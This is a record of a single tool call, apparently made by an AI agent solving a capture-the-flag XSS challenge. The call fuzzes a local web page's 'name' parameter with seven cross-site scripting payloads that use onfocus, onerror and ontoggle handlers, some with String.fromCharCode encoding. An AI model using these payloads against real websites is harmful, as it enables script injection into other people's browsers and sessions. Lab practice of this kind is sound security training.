# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试事件处理/属性注入类 payload，寻找触发 Congratulations 与 flag 的解法","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"exclude-size":"880-945","fuzztag":true,"identifier":"matrix2","max-body-size":1400,"query":{"name":"{{params(x)}}"},"regexp-match":"Congratulations|FLAG\\{|flag","timeout":10,"url":"http://127.0.0.1:32970/page","variables":{"x":["\" autofocus onfocus=alert('XSS') x=\"","\" onfocus=alert('XSS') autofocus=\"","\" autofocus onfocus=alert(String.fromCharCode(88,83,83)) x=\"","\"\u003e\u003cimg src=x onerror=alert(String.fromCharCode(88,83,83))\u003e","\"\u003e\u003cdetails open ontoggle=alert('XSS')\u003e","\"\u003e\u003cvideo src=x onerror=alert('XSS')\u003e","\"\u003e\u003cimg src=1 onerror=alert('XSS')\u003e"]}},"identifier":"matrix2"}
```

